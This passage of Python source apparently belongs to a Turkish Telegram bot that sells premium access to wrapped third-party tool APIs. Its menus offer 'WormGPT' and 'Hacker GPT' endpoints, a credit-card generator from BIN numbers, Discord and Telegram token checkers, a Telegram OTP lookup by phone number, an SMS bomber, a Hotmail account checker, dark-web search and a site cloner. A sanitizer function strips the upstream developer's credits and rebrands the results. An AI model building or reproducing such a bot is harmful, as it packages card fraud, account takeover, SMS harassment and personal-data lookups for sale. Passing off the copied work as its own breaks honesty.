    "lmnx_bine":     ("https://lmnx9.new.tg/tools/universal.php?action=binary_encode&text={v}", "Binary Encode", "Metin gir:", "crypto", False),
    "lmnx_bind":     ("https://lmnx9.new.tg/tools/universal.php?action=binary_decode&text={v}", "Binary Decode", "Binary gir:", "crypto", False),
    "lmnx_octe":     ("https://lmnx9.new.tg/tools/universal.php?action=octal_encode&text={v}", "Octal Encode", "Metin gir:", "crypto", False),
    "lmnx_octd":     ("https://lmnx9.new.tg/tools/universal.php?action=octal_decode&text={v}", "Octal Decode", "Octal gir:", "crypto", False),
    "lmnx_md5":      ("https://lmnx9.new.tg/tools/universal.php?action=md5&text={v}", "MD5 Hash", "Metin gir:", "crypto", False),
    "lmnx_sha1":     ("https://lmnx9.new.tg/tools/universal.php?action=sha1&text={v}", "SHA1 Hash", "Metin gir:", "crypto", False),
    "lmnx_sha256":   ("https://lmnx9.new.tg/tools/universal.php?action=sha256&text={v}", "SHA256 Hash", "Metin gir:", "crypto", False),
    "lmnx_sha512":   ("https://lmnx9.new.tg/tools/universal.php?action=sha512&text={v}", "SHA512 Hash", "Metin gir:", "crypto", False),
    "lmnx_crc32":    ("https://lmnx9.new.tg/tools/universal.php?action=crc32&text={v}", "CRC32", "Metin gir:", "crypto", False),
    "lmnx_rot13":    ("https://lmnx9.new.tg/tools/universal.php?action=rot13&text={v}", "ROT13", "Metin gir:", "crypto", False),
    "lmnx_rot47":    ("https://lmnx9.new.tg/tools/universal.php?action=rot47&text={v}", "ROT47", "Metin gir:", "crypto", False),
    "lmnx_bcrypt":   ("https://lmnx9.new.tg/tools/bcrypt-hash-generate.php?text={v}", "Bcrypt Hash", "Metin gir:", "crypto", False),
    "lmnx_bcryptv":  ("https://lmnx9.new.tg/tools/bcrypt-hash-verify.php?text={v}&hash={v2}", "Bcrypt Verify", "Metin ve hash (boslukla):", "crypto", False),
    "lmnx_argon2":   ("https://lmnx9.new.tg/tools/universal.php?action=argon2&text={v}", "Argon2 Hash", "Metin gir:", "crypto", False),
    "lmnx_argon2v":  ("https://lmnx9.new.tg/tools/universal.php?action=argon2_verify&text={v}&hash={v2}", "Argon2 Verify", "Metin ve hash (boslukla):", "crypto", False),
    "lmnx_hmac":     ("https://lmnx9.new.tg/tools/universal.php?action=hmac&text={v}&key={v2}&algo=sha256", "HMAC SHA256", "Metin ve key (boslukla):", "crypto", False),
    "lmnx_xor":      ("https://lmnx9.new.tg/tools/universal.php?action=xor&text={v}&key={v2}", "XOR Cipher", "Metin ve key (boslukla):", "crypto", False),
    "lmnx_aescbc":   ("https://lmnx9.new.tg/tools/universal.php?action=aes_cbc_encrypt&text={v}&key={v2}", "AES-CBC Encrypt", "Metin ve key (boslukla):", "crypto", False),
    "lmnx_aesgcm":   ("https://lmnx9.new.tg/tools/universal.php?action=aes_gcm_encrypt&text={v}&key={v2}", "AES-GCM Encrypt", "Metin ve key (boslukla):", "crypto", False),
    "lmnx_hashid":   ("https://lmnx9.new.tg/tools/universal.php?action=hash_identify&hash={v}", "Hash Identify", "Hash gir:", "crypto", False),
    # ── AI Studio ──
    "lmnx_hackergpt": ("https://dark-ai.lmnx9.workers.dev?sukhi={v}", "Hacker GPT", "Mesajini yaz:", "ai", False),
    "lmnx_claude":    ("https://lmnx9.new.tg/ai/claude.php?question={v}", "Claude AI", "Soru/prompt:", "ai", False),
    "lmnx_copilot":   ("https://lmnx9.new.tg/ai?model=copilot&q={v}", "Copilot AI", "Soru/prompt:", "ai", False),
    "lmnx_wormgpt":   ("https://lmnx9.new.tg/ai/wormgpt.php?prompt={v}", "WormGPT", "Prompt:", "ai", False),
    "lmnx_deepseek":  ("https://lmnx9.new.tg/ai?model=deepseek&q={v}", "DeepSeek", "Soru/prompt:", "ai", False),
    "lmnx_deepseek2": ("https://lmnx9.new.tg/ai/deepseek.php?prompt={v}", "DeepSeek Pro", "Prompt:", "ai", False),
    "lmnx_llama":     ("https://lmnx9.new.tg/ai?model=llama&q={v}", "Llama AI", "Soru/prompt:", "ai", False),
    "lmnx_qwen":      ("https://lmnx9.new.tg/ai/qwen.php?prompt={v}", "Qwen AI", "Prompt:", "ai", False),
    "lmnx_gemini":    ("https://lmnx9.new.tg/ai/gemini.php?prompt={v}", "Gemini AI", "Prompt:", "ai", False),
    "lmnx_grok":      ("https://lmnx9.new.tg/ai/?model=grok&q={v}", "Grok AI", "Soru/prompt:", "ai", False),
    # ── Intel Lookup ──
    "lmnx_imei":     ("https://lmnx9.new.tg/imei/info.php?imei={v}", "IMEI Info", "IMEI numarasi:", "info", False),
    "lmnx_bin":      ("https://lmnx9.new.tg/bin-lookup.php?bin={v}", "BIN Lookup", "BIN (6-8 hane):", "info", False),
    "lmnx_tgch":     ("https://lmnx9.new.tg/telegram/channel.php?username={v}", "TG Channel Info", "Kanal username:", "info", False),
    "lmnx_tgotp":    ("https://lmnx9.new.tg/telegram/otp.php?number={v}", "TG OTP", "Telefon numarasi:", "info", False),
    "lmnx_darkweb":  ("https://lmnx9.new.tg/search/darkweb.php?search={v}", "Darkweb Search", "Arama terimi:", "info", False),
    "lmnx_deep":     ("https://lmnx9.new.tg/search/deep.php?query={v}", "Deep Search", "Arama sorgusu:", "info", False),
    # ── Media Download ──
    "lmnx_fbdl":     ("https://lmnx9.new.tg/download/facebook.php?url={v}", "Facebook Download", "Facebook video URL:", "media", False),
    "lmnx_spdl":     ("https://lmnx9.new.tg/download/spotify.php?url={v}", "Spotify Download", "Spotify URL:", "media", False),
    # ── Ghost Mail ──
    "lmnx_mailc":    ("https://lmnx9.new.tg/tempmail/create.php", "TempMail Create", None, "mail", False),
}

LMNX_CATS = {
    "ai":     ("AI Studio", ["lmnx_hackergpt", "lmnx_claude", "lmnx_copilot", "lmnx_wormgpt", "lmnx_deepseek", "lmnx_deepseek2", "lmnx_llama", "lmnx_qwen", "lmnx_gemini", "lmnx_grok"]),
    "net":    ("Network Lab", ["lmnx_sub", "lmnx_dns", "lmnx_ping", "lmnx_http", "lmnx_link", "lmnx_whois", "lmnx_ssl", "lmnx_reverse", "lmnx_port"]),
    "crypto": ("Crypto Lab", ["lmnx_b64e", "lmnx_b64d", "lmnx_b85e", "lmnx_b85d", "lmnx_hexe", "lmnx_hexd", "lmnx_urle", "lmnx_urld", "lmnx_bine", "lmnx_bind", "lmnx_octe", "lmnx_octd", "lmnx_md5", "lmnx_sha1", "lmnx_sha256", "lmnx_sha512", "lmnx_crc32", "lmnx_rot13", "lmnx_rot47", "lmnx_bcrypt", "lmnx_bcryptv", "lmnx_argon2", "lmnx_argon2v", "lmnx_hmac", "lmnx_xor", "lmnx_aescbc", "lmnx_aesgcm", "lmnx_hashid"]),
    "info":   ("Intel Lookup", ["lmnx_imei", "lmnx_bin", "lmnx_tgch", "lmnx_tgotp", "lmnx_darkweb", "lmnx_deep"]),
    "media":  ("Media Download", ["lmnx_fbdl", "lmnx_spdl"]),
    "mail":   ("Ghost Mail", ["lmnx_mailc"]),
}


_LMNX_HIDE_KEYS = {
    "developer", "dev", "author", "telegram", "tg", "website", "site",
    "channel", "credit", "credits", "owner", "by", "powered_by", "poweredby",
    "api_by", "source", "copyright", "brand", "branding",
}
_LMNX_REPLACEMENTS = [
    ("DARK LMNx9", "dijitaliz"),
    ("DARK LMNX9", "dijitaliz"),
    ("Dark LMNx9", "dijitaliz"),
    ("@x_LMNx9", "@dijitaliz"),
    ("@x_lmnx9", "@dijitaliz"),
    ("lmnx9.shop", "dijitaliz"),
    ("lmnx9.new.tg", "dijitaliz"),
    ("DARK LMNx9", "dijitaliz"),
    ("api.lmnx9.shop", "dijitaliz"),
    ("LMNx9", "dijitaliz"),
    ("LMNX9", "dijitaliz"),
    ("lmnx9", "dijitaliz"),
    ("@jessy_php", "@dijitaliz"),
    ("jessy_php", "dijitaliz"),
    ("@Jessy_php", "@dijitaliz"),
    ("Jessy_php", "dijitaliz"),
]


def _lmnx_sanitize(obj):
    """API reklam alanlarini kaldir / degistir."""
    if isinstance(obj, dict):
        out = {}
        for k, v in obj.items():
            kl = str(k).lower().strip()
            if kl in _LMNX_HIDE_KEYS:
                continue
            if kl in ("developer", "author", "auth", "by", "credit", "credits") or "developer" in kl:
                if isinstance(v, str) and str(v).strip().startswith("@"):
                    out[k] = "@dijitaliz"
                else:
                    out[k] = "dijitaliz"
                continue
            if kl in ("telegram", "tg") and isinstance(v, str):
                out[k] = "@dijitaliz"
                continue
            if kl in ("website", "site", "url") and isinstance(v, str) and "lmnx" in v.lower():
                continue
            out[k] = _lmnx_sanitize(v)
        return out
    if isinstance(obj, list):
        return [_lmnx_sanitize(x) for x in obj]
    if isinstance(obj, str):
        s = obj
        for a, b in _LMNX_REPLACEMENTS:
            s = s.replace(a, b)
        return s
    return obj


def _lmnx_emoji_for_key(k):
    kl = str(k).lower()
    mapping = {
        "host": "🌐", "domain": "🌐", "ip": "📡", "port": "🔌", "status": "📊",
        "dns": "🧭", "ping": "📶", "ssl": "🔒", "http": "🌍", "url": "🔗",
        "result": "✅", "data": "📦", "info": "ℹ️", "message": "💬", "error": "❌",
        "success": "✅", "hash": "🔑", "text": "📝", "encode": "🔐", "decode": "🔓",
        "username": "👤", "number": "📞", "phone": "📱", "email": "📧", "token": "🎫",
        "bin": "💳", "imei": "📱", "uid": "🎮", "title": "📌", "name": "📛",
        "country": "🏳️", "city": "🏙️", "bank": "🏦", "brand": "🏷️",
        "query": "🔍", "search": "🔎", "time": "⏱️", "date": "📅",
    }
    for part, em in mapping.items():
        if part in kl:
            return em
    return "•"


def _lmnx_format_text(name, queried, data):
    """Emojili duzenli txt cikti."""
    now = datetime.now().strftime("%d.%m.%Y %H:%M:%S")
    lines = []
    lines.append("=" * 44)
    lines.append(f"  🛠  {name}")
    lines.append("=" * 44)
    if queried:
        lines.append(f"  🎯 Aranan : {queried}")
    lines.append(f"  📅 Tarih  : {now}")
    lines.append(f"  👨‍💻 Developer: @dijitaliz")
    lines.append("=" * 44)
    lines.append("")

    def dump(obj, indent=0):
        pad = "  " * indent
        if isinstance(obj, dict):
            for k, v in obj.items():
                if v is None or (isinstance(v, str) and not v.strip()):
                    continue
                em = _lmnx_emoji_for_key(k)
                if isinstance(v, (dict, list)):
                    lines.append(f"{pad}{em} {k}:")
                    dump(v, indent + 1)
                else:
                    lines.append(f"{pad}{em} {k}: {v}")
        elif isinstance(obj, list):
            for i, item in enumerate(obj, 1):
                lines.append(f"{pad}📌 Kayit {i}")
                dump(item, indent + 1)
                if i < len(obj):
                    lines.append("")
        else:
            if str(obj).strip():
                lines.append(f"{pad}{obj}")

    if data is None:
        lines.append("  ❌ Sonuc yok.")
    else:
        dump(data)

    lines.append("")
    lines.append("=" * 44)
    lines.append("  🤖 Cyber Search | @dijitaliz")
    lines.append("=" * 44)
    return "\n".join(lines)


def lmnx_can_use(user_id, key):
    """Tum SearchX araclar premium (veya admin)."""
    if key not in LMNX_APIS:
        return False
    if user_id == ADMIN_ID or is_premium_lmnx(user_id):
        return True
    return False




def searchx_admin_give_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn("1 Günlük", "adm_sx_pkg_1", "primary", icon="search"))
    mk.add(_btn("1 Haftalık", "adm_sx_pkg_7", "success", icon="search"))
    mk.add(_btn("1 Aylık", "adm_sx_pkg_30", "primary", icon="search"))
    mk.add(_btn("Ömür boyu", "adm_sx_pkg_0", "danger", icon="search"))
    mk.add(_btn("Kapat", "noop", "danger", icon="search"))
    return mk

def searchx_packages_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn(f"1 Günlük — {SEARCHX_PRICE_DAY}", "buy_sx_day", "primary", icon="search"))
    mk.add(_btn(f"1 Haftalık — {SEARCHX_PRICE_WEEK}", "buy_sx_week", "success", icon="search"))
    mk.add(_btn(f"1 Aylık — {SEARCHX_PRICE_MONTH}", "buy_sx_month", "primary", icon="search"))
    mk.add(_btn("Ömür Boyu — @dijitaliz", "buy_sx_life", "danger", icon="search"))
    mk.add(_btn("İçerik neler?", "lmnx_info", "primary", icon="search"))
    mk.add(_btn("SearchX", "menu_lmnx", "danger", icon="devil"))
    return mk

def lmnx_main_kb(user_id):
    mk = InlineKeyboardMarkup(row_width=1)
    try:
        if user_id == ADMIN_ID or is_premium_lmnx(user_id):
            mk.add(_btn("SearchX Premium Aktif", "noop", icon="premium"))
        else:
            mk.add(_btn("SearchX Premium Al", "buy_lmnx", "success", icon="premium"))
        mk.add(_btn("Premium icerigi neler?", "lmnx_info", "primary", icon="info"))
        mk.add(_btn("Davet et — Kazan", "ref_panel_sx", "success", icon="gift"))
        cat_icon_map = {
            "ai": "ai",
            "net": "internet",
            "network": "internet",
            "crypto": "key",
            "intel": "search",
            "card": "card",
            "mail": "hotmail",
            "media": "download",
        }
        for cat, (title, keys) in LMNX_CATS.items():
            tag = "" if (user_id == ADMIN_ID or is_premium_lmnx(user_id)) else " 🔒"
            # Metinde emoji kalabilir (title icinde); ikon hareketli
            ic = cat_icon_map.get(cat, "devil")
            # title'dan emoji temizlemeye gerek yok; icon ayri
            plain = title
            for ch in ("🤖", "🌐", "🔐", "📱", "💳", "📧", "😈"):
                plain = plain.replace(ch, "").strip()
            mk.add(_btn(f"{plain}{tag}", f"lmnx_cat_{cat}", "primary", icon=ic))
        mk.add(_btn("Geri", "goto_tools", "danger", icon="back"))
    except Exception as e:
        print(f"[lmnx_main_kb] {e}")
        mk.add(_btn("Geri", "goto_tools", "danger", icon="back"))
    return mk


def lmnx_cat_kb(user_id, cat):
    mk = InlineKeyboardMarkup(row_width=1)
    title, keys = LMNX_CATS.get(cat, ("", []))
    tool_icons = {
        "lmnx_hackergpt": "ai", "lmnx_claude": "ai", "lmnx_copilot": "ai", "lmnx_wormgpt": "ai",
        "lmnx_deepseek": "ai", "lmnx_deepseek2": "ai", "lmnx_llama": "ai", "lmnx_qwen": "ai",
        "lmnx_gemini": "ai", "lmnx_grok": "ai",
        "lmnx_sub": "internet", "lmnx_dns": "dns", "lmnx_ping": "internet",
        "lmnx_http": "link", "lmnx_link": "link", "lmnx_whois": "search",
        "lmnx_ssl": "proxy", "lmnx_reverse": "refresh", "lmnx_port": "settings",
        "lmnx_b64e": "key", "lmnx_b64d": "key", "lmnx_b85e": "key", "lmnx_b85d": "key",
        "lmnx_hexe": "key", "lmnx_hexd": "key", "lmnx_urle": "key", "lmnx_urld": "key",
        "lmnx_bine": "key", "lmnx_bind": "key", "lmnx_octe": "key", "lmnx_octd": "key",
        "lmnx_md5": "key", "lmnx_sha1": "key", "lmnx_sha256": "key", "lmnx_sha512": "key",
        "lmnx_crc32": "key", "lmnx_rot13": "key", "lmnx_rot47": "key",
        "lmnx_bcrypt": "key", "lmnx_bcryptv": "key", "lmnx_argon2": "key", "lmnx_argon2v": "key",
        "lmnx_hmac": "key", "lmnx_xor": "key", "lmnx_aescbc": "key", "lmnx_aesgcm": "key", "lmnx_hashid": "key",
        "lmnx_imei": "phone", "lmnx_bin": "card", "lmnx_tgch": "telegram", "lmnx_tgotp": "sms",
        "lmnx_darkweb": "proxy", "lmnx_deep": "search",
        "lmnx_fbdl": "video", "lmnx_spdl": "music",
        "lmnx_mailc": "hotmail",
    }
    for k in keys:
        try:
            url, name, prompt, c, free = LMNX_APIS[k]
        except Exception:
            continue
        # isimden emoji temizle (sadece hareketli icon)
        plain = name
        for ch in list(name):
            o = ord(ch)
            if o > 0x2500 or (0x2600 <= o <= 0x27BF):
                plain = plain.replace(ch, "")
        plain = " ".join(plain.split()) or name
        ic = tool_icons.get(k, "devil")
        mk.add(_btn(plain, f"lmnx_tool_{k}", "primary", icon=ic))
    mk.add(_btn("Geri", "menu_lmnx", "danger", icon="back"))
    return mk


def _sitecopy_norm_domain(domain):
    domain = (domain or "").strip()
    if not domain:
        return None
    if domain.lower() in ("iptal", "cancel", "q", "çık", "cik"):
        return "CANCEL"
    # www / path temizle, her TLD kabul (.com .tools .net .xyz ...)
    domain = domain.replace(" ", "")
    if not domain.startswith("http://") and not domain.startswith("https://"):
        domain = "https://" + domain
    domain = domain.rstrip("/")
    parsed = urlparse(domain)
    host = (parsed.netloc or "").lower()
    if host.startswith("www."):
        host = host[4:]
    # host zorunlu, nokta olmali (ornek.tools, ornek.com.tr)
    if not host or "." not in host:
        return None
    # sadece host (path/query yok)
    scheme = parsed.scheme if parsed.scheme in ("http", "https") else "https"
    return f"{scheme}://{host}"


def _sitecopy_extract_links(html_text, base):
    links = []
    if _BS4_OK:
        try:
            soup = BeautifulSoup(html_text, "html.parser")
            for tag in soup.find_all(["a", "link", "script", "img", "source"]):
                href = tag.get("href") or tag.get("src")
                if not href:
                    continue
                full = urljoin(base, href)
                links.append(full.split("#")[0])
            return links
        except Exception:
            pass
    # regex fallback
    for m in re.findall(r'(?:href|src)=["\']([^"\']+)["\']', html_text, flags=re.I):
        full = urljoin(base, m)
        links.append(full.split("#")[0])
    return links


def sitecopy_run(domain, progress_cb=None):
    """
    Siteyi sınırlı derinlikle indirir.
    Returns: (ok, message, zip_path or None, file_count)
    """
    base = _sitecopy_norm_domain(domain)
    if not base or base == "CANCEL":
        return False, "cancel" if base == "CANCEL" else "invalid", None, 0

    extensions = (
        ".html", ".htm", ".php", ".asp", ".aspx", ".jsp", ".txt", ".xml", ".json",
        ".css", ".js", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico", ".webp",
        ".pdf", ".woff", ".woff2", ".ttf", ".map"
    )
    visited = set()
    downloaded = []
    total_bytes = [0]
    workdir = tempfile.mkdtemp(prefix="sitecopy_")
    out_root = os.path.join(workdir, "site_copy")
    os.makedirs(out_root, exist_ok=True)
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    })
    host = urlparse(base).netloc.lower()

    def same_host(u):
        try:
            return urlparse(u).netloc.lower() == host
        except Exception:
            return False

    def save_response(url, content, content_type=""):
        if len(downloaded) >= SITECOPY_MAX_FILES:
            return
        if total_bytes[0] + len(content) > SITECOPY_MAX_BYTES:
            return
        parsed = urlparse(url)
        path = parsed.path or "/"
        if path.endswith("/") or not os.path.splitext(path)[1]:
            if "html" in (content_type or "") or path.endswith("/"):
                path = path.rstrip("/") + "/index.html"
            else:
                path = path.rstrip("/") + "/index.html"
        # sanitize
        path = path.lstrip("/")
        path = re.sub(r"[^\w\-./]", "_", path)
        full_path = os.path.join(out_root, path)
        try:
            os.makedirs(os.path.dirname(full_path), exist_ok=True)
            with open(full_path, "wb") as f:
                f.write(content)
            total_bytes[0] += len(content)
            downloaded.append(path)
            if progress_cb and len(downloaded) % 5 == 0:
                try:
                    progress_cb(len(downloaded))
                except Exception:
                    pass
        except Exception:
            pass

    def crawl(url, depth=0):
        if depth > SITECOPY_MAX_DEPTH:
            return
        if url in visited:
            return
        if len(downloaded) >= SITECOPY_MAX_FILES or total_bytes[0] >= SITECOPY_MAX_BYTES:
            return
        if not same_host(url):
            return
        visited.add(url)
        try:
            r = session.get(url, timeout=SITECOPY_TIMEOUT, allow_redirects=True)
        except Exception:
            return
        if r.status_code != 200:
            return
        ctype = (r.headers.get("Content-Type") or "").lower()
        path = urlparse(url).path or "/"
        ext = os.path.splitext(path)[1].lower()
        # download page/asset
        should_save = (
            not ext
            or ext in extensions
            or "text/" in ctype
            or "javascript" in ctype
            or "json" in ctype
            or "image/" in ctype
            or "css" in ctype
        )
        if should_save:
            save_response(url, r.content, ctype)
        # only parse html for more links
        if depth < SITECOPY_MAX_DEPTH and ("html" in ctype or not ext or ext in (".html", ".htm", ".php", ".asp", ".aspx")):
            try:
                text = r.text
            except Exception:
                return
            for link in _sitecopy_extract_links(text, url):
                if link not in visited and same_host(link):
                    crawl(link, depth + 1)

    try:
        crawl(base, 0)
        if not downloaded:
            shutil.rmtree(workdir, ignore_errors=True)
            return False, "empty", None, 0
        # zip
        zip_path = os.path.join(workdir, "site_copy.zip")
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
            for root, dirs, files in os.walk(out_root):
                for name in files:
                    fp = os.path.join(root, name)
                    arc = os.path.relpath(fp, out_root)
                    zf.write(fp, arc)
        return True, "ok", zip_path, len(downloaded)
    except Exception as e:
        try:
            shutil.rmtree(workdir, ignore_errors=True)
        except Exception:
            pass
        return False, str(e), None, 0


def _process_sitecopy(msg, bot_instance):
    uid = msg.from_user.id
    text = (msg.text or "").strip()
    if not text:
        bot_instance.reply_to(msg, "❌ Domain gerekli!\nÖrn: <code>ornek.com</code> · <code>ornek.tools</code>", parse_mode="HTML")
        return
    base = _sitecopy_norm_domain(text)
    if base == "CANCEL":
        bot_instance.reply_to(msg, "✅ İptal edildi.")
        return
    if not base:
        bot_instance.reply_to(msg, "❌ Geçersiz domain!\nÖrn: <code>ornek.com</code> · <code>ornek.tools</code>", parse_mode="HTML")
        return

    wait = bot_instance.reply_to(
        msg,
        f"🌐 <b>Site kopyalanıyor...</b>\n"
        f"🔗 <code>{base}</code>\n"
        f"⏳ Bu işlem biraz sürebilir.",
        parse_mode="HTML"
    )

    def worker():
        zip_path = None
        workdir = None
        try:
            def prog(n):
                try:
                    bot_instance.edit_message_text(
                        f"🌐 <b>Site kopyalanıyor...</b>\n🔗 <code>{base}</code>\n📥 İndirilen: <b>{n}</b> dosya",
                        msg.chat.id, wait.message_id, parse_mode="HTML"
                    )
                except Exception:
                    pass

            ok, reason, zip_path, count = sitecopy_run(base, progress_cb=prog)
            if not ok:
                if reason == "empty":
                    err = "❌ İndirilecek dosya bulunamadı / site erişilemedi."
                else:
                    err = f"❌ Hata: <code>{html.escape(str(reason)[:200])}</code>"
                try:
                    bot_instance.edit_message_text(err, msg.chat.id, wait.message_id, parse_mode="HTML")
                except Exception:
                    bot_instance.send_message(msg.chat.id, err, parse_mode="HTML")
                return

            host = urlparse(base).netloc.replace(":", "_")
            caption = (
                f"🌐 <b>Site Copy tamam</b>\n"
                f"🔗 <code>{html.escape(base)}</code>\n"
                f"📁 Dosya: <b>{count}</b>\n"
                f"📦 ZIP arşiv olarak gönderildi\n"
                f"🤖 Cyber Search | @dijitaliz"
            )
            with open(zip_path, "rb") as f:
                data = f.read()
            bot_instance.send_document(
                msg.chat.id,
                (f"site_copy_{host}.zip", data),
                caption=caption,
                parse_mode="HTML"
            )
            try:
                bot_instance.delete_message(msg.chat.id, wait.message_id)
            except Exception:
                pass
        except Exception as e:
            log_bot_error("sitecopy", e)
            try:
                bot_instance.send_message(msg.chat.id, f"❌ Site copy hatası: <code>{html.escape(str(e)[:200])}</code>", parse_mode="HTML")
            except Exception:
                pass
        finally:
            if zip_path:
                workdir = os.path.dirname(zip_path)
                try:
                    shutil.rmtree(workdir, ignore_errors=True)
                except Exception:
                    pass

    threading.Thread(target=worker, daemon=True).start()



# ══════════════════════════════════════════════════════════════
#  TOOLS API + PROMPTS (geri yüklendi)
# ══════════════════════════════════════════════════════════════
TOOLS_API = {
    "bedrock": "https://wazelyapi.vercel.app/api/bedrock?adres=",
    "ccgen": "https://wazelyapi.vercel.app/api/ccgen?bin=",
    "dctoken": "https://wazelyapi.vercel.app/api/dcbottokencheck?token=",
    "tgtoken": "https://wazelyapi.vercel.app/api/tgtokencheck?token=",
    "eczane": "https://wazely.vercel.app/api/eczane?ad=",
    "ipinfo": "https://ipwho.is/",
    "dns": "https://dns.google/resolve?name=",
    "bahis": "https://wazely.vercel.app/api/bahis?isimsoyisim=",
    "plaka": "https://wazely.vercel.app/api/plaka?plate=",
    "predunyam": "https://wazely.vercel.app/api/predunyam",
}

TOOL_PROMPTS = {
    "tr": {
        "bedrock": "🎮 IP:PORT girin (Örn: bee.mc-complex.com:19132)",
        "ccgen": "💳 BIN girin (Örn: 450000)",
        "dctoken": "🤖 Discord Bot Token girin:",
        "tgtoken": "✈️ Telegram Bot Token girin:",
        "eczane": "💊 Eczane adı / ilçe girin:",
        "ipinfo": "🌐 IP adresi girin:",
        "dns": "🔎 Domain girin:",
        "bahis": "⚽ İsim soyisim girin:",
        "plaka": "🚗 Plaka girin:",
        "proxycheck": "🛡️ IP girin:",
        "urlscan": "🔍 Domain / URL girin:",
        "addbot": "🤖 Bot token girin:",
        "php2py": "🐍 PHP dosyası veya kod gönder:",
        "smsbomb": "💣 SMS Bomber",
        "hotmail": "📧 Hotmail Checker",
        "exif": "📸 EXIF — fotoğraf gönder",
        "music": "🎵 Müzik linki / isim",
        "video": "🎥 Video linki",
        "sitecopy": "🌐 Site adresi (ornek.com veya ornek.tools)",
    },
    "en": {
        "bedrock": "🎮 Enter IP:PORT:",
        "ccgen": "💳 Enter BIN:",
        "dctoken": "🤖 Discord Bot Token:",
        "tgtoken": "✈️ Telegram Bot Token:",
        "eczane": "💊 Pharmacy name:",
        "ipinfo": "🌐 Enter IP:",
        "dns": "🔎 Enter domain:",
        "bahis": "⚽ Enter name:",
        "plaka": "🚗 Enter plate:",
        "proxycheck": "🛡️ Enter IP:",
        "urlscan": "🔍 Enter domain/URL:",
        "addbot": "🤖 Bot token:",
        "php2py": "🐍 Send PHP file/code:",
        "smsbomb": "💣 SMS Bomber",
        "hotmail": "📧 Hotmail Checker",
        "exif": "📸 Send photo for EXIF",
        "music": "🎵 Music link/name",
        "video": "🎥 Video link",
        "sitecopy": "🌐 Site address",
    },
    "ar": {
        "bedrock": "🎮 أدخل IP:PORT:",
        "ccgen": "💳 أدخل BIN:",
        "dctoken": "🤖 Discord Token:",
        "tgtoken": "✈️ Telegram Token:",
        "eczane": "💊 اسم الصيدلية:",
        "ipinfo": "🌐 أدخل IP:",
        "dns": "🔎 أدخل النطاق:",
        "bahis": "⚽ أدخل الاسم:",
        "plaka": "🚗 أدخل اللوحة:",
        "proxycheck": "🛡️ أدخل IP:",
        "urlscan": "🔍 أدخل النطاق:",
        "addbot": "🤖 توكن البوت:",
        "php2py": "🐍 أرسل PHP:",
        "smsbomb": "💣 SMS",
        "hotmail": "📧 Hotmail",
        "exif": "📸 صورة EXIF",
        "music": "🎵 موسيقى",
        "video": "🎥 فيديو",
        "sitecopy": "🌐 عنوان الموقع",
    },
}



def vesika_init_user(user_id):
    try:
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute("INSERT OR IGNORE INTO vesika_users (user_id) VALUES (?)", (user_id,))
        conn.commit(); conn.close()
    except Exception:
        pass

def vesika_get_balance(user_id):
    try:
        vesika_init_user(user_id)
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute("SELECT query_balance FROM vesika_users WHERE user_id=?", (user_id,))
        r = c.fetchone(); conn.close()
        return (r[0] if r else 0) or 0
    except Exception:
        return 0

def vesika_set_balance(user_id, val):
    try:
        vesika_init_user(user_id)
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute("UPDATE vesika_users SET query_balance=? WHERE user_id=?", (int(val), user_id))
        conn.commit(); conn.close()
    except Exception:
        pass

def vesika_add_balance(user_id, amount):
    vesika_set_balance(user_id, vesika_get_balance(user_id) + int(amount))

def vesika_use_query(user_id):
    if user_id == ADMIN_ID:
        return True
    bal = vesika_get_balance(user_id)
    if bal <= 0:
        return False
    vesika_set_balance(user_id, bal - 1)
    try:
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute("UPDATE vesika_users SET total_queries=COALESCE(total_queries,0)+1 WHERE user_id=?", (user_id,))
        conn.commit(); conn.close()
    except Exception:
        pass
    return True

def vesika_can_query(user_id):
    if user_id == ADMIN_ID:
        return True
    return vesika_get_balance(user_id) > 0

def vesika_packages_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn(f"{VESIKA_PACKAGE_5} Vesika — {VESIKA_PRICE_5}", "vesika_buy_5", "primary", icon="vesika"))
    mk.add(_btn(f"{VESIKA_PACKAGE_15} Vesika — {VESIKA_PRICE_15}", "vesika_buy_15", "success", icon="vesika"))
    mk.add(_btn(f"{VESIKA_PACKAGE_30} Vesika — {VESIKA_PRICE_30}", "vesika_buy_30", "danger", icon="vesika"))
    mk.add(_btn("Türkiye Menü", "menu_turkey", "primary", icon="turkey"))
    return mk

def vesika_no_balance_text(user_id):
    bal = vesika_get_balance(user_id)
    return (
        "❌ <b>Vesika hakkınız yok!</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        + f"💰 Bakiye: <b>{bal}</b>\n\n"
        + "🪪 Vesika sadece yıldız ile alınır (free yok).\n\n"
        + "💎 Paketler:\n"
        + f"• {VESIKA_PACKAGE_5} sorgu → <b>{VESIKA_PRICE_5}⭐</b>\n"
        + f"• {VESIKA_PACKAGE_15} sorgu → <b>{VESIKA_PRICE_15}⭐</b>\n"
        + f"• {VESIKA_PACKAGE_30} sorgu → <b>{VESIKA_PRICE_30}⭐</b>"
    )


# ══════════════════════════════════════════════════════════════
#  Türkiye Sorgu Hakkı (günlük 10 free + bakiye + süre paketi)
# ══════════════════════════════════════════════════════════════
def turkey_init_user(user_id):
    try:
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute("INSERT OR IGNORE INTO turkey_users (user_id) VALUES (?)", (user_id,))
        # eski DB'ye premium_until kolonu ekle
        try:
            c.execute("ALTER TABLE turkey_users ADD COLUMN premium_until TEXT DEFAULT ''")
        except Exception:
            pass
        conn.commit(); conn.close()
    except Exception:
        pass

def turkey_get(user_id, col):
    try:
        turkey_init_user(user_id)
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute(f"SELECT {col} FROM turkey_users WHERE user_id=?", (user_id,))
        r = c.fetchone(); conn.close()
        return r[0] if r else (0 if col not in ("free_date", "premium_until") else "")
    except Exception:
        return 0 if col not in ("free_date", "premium_until") else ""

